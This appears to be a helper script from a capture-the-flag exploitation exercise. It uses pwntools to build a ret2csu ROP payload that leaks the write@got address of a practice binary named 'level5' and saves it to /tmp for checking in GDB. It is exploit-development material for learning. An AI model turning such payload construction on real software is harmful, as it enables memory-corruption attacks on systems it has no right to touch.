#!/usr/bin/env python3
"""生成 ret2csu 的 GDB 验证输入。"""

import importlib.util
from pathlib import Path

from pwn import ELF

CASE_DIR = Path(__file__).resolve().parent.parent
SOLVE_PATH = CASE_DIR / "solve.py"

spec = importlib.util.spec_from_file_location("ret2csu_solve", SOLVE_PATH)
solve = importlib.util.module_from_spec(spec)
spec.loader.exec_module(solve)

elf = ELF(str(CASE_DIR / "target" / "level5"), checksec=False)
write_got = elf.got["write"]
main_addr = elf.symbols["main"]

with open("/tmp/ret2csu_in.txt", "wb") as f:
    f.write(b"hello\n")

payload1 = solve.csu(0, 1, write_got, 8, write_got, 1, main_addr)
with open("/tmp/ret2csu_payload1.bin", "wb") as f:
    f.write(payload1)

print(f"payload1: {len(payload1)} bytes")
print(f"write@got={write_got:#x}, main={main_addr:#x}")
